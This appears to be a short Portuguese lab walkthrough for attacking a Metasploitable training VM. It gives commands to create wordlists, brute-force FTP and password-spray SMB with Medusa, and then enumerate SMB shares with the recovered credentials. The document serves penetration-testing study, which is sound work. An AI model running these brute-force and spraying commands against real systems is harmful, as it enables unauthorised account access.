## Enumeração
# Utilização do comando FTP
ftp 192.168.56.101(IP Metasploitable)


# Criação dos dicionários
echo -e "user\nmsfadmin\nadmin\nroot" > user.txt - Criar dicionário de usuários

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt - Criar dicionário de senhas

# Momento da entrada no medusa
medusa -h 192.168.56.101 -U user.txt -P pass.txt -M ftp -t 6 

# Criação do dicionário para enumeração
echo -e "user\nmsfadmin\nservice" > smb_users.txt 

echo -e "password/n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

# Momento de utilizar os dicionários
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

Explicação das flags
-h => aponta o target
-M -> Modulo especifico para SMB
t-> threads simultaneas
T - 50 Host paralelos

# Após a descoberta dos dados
smbclient -L //192.168.56.101 -U msfadmin
utilizamos as credenciais que descobrimos.